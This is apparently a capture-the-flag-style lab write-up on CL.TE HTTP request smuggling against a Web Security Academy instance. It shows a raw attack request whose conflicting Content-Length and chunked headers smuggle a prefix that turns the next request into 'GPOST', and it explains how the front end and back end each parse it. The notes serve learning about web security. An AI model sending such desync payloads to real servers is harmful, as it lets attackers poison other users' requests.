# CL.TE Lab exercise
>[!TIP] GOAL: Smuggle a request to the back-end server, so that the next request processed by the back-end server appears to use the method GPOST


### Attack Request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked
\r\n
0\r\n
\r\n
G
```
Front-end:
- Reads `Content-Length: 6` for content
```
0\r\n
\r\n
G
```
Back-end:
- Reads `Transfer-Encoding: chunked`
- `0` as `Content Length`
- `\r\n` as body content
- `G` is smuggled into the next request

![alt text](image-7.png)

#### Normal Request
```
POST / HTTP/1.1
Host: 0acc006903e109a782fe7fc8005a00cd.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 7
\r\n
foo=bar
```
Front-end:
- Reads fine `foo=bar`
Back-end reads:
- `G` as the previous content of the smuggled request and appends it to the new one
> [!WARNING] As a response the Back-end alerts "Unrecognized method GPOST"
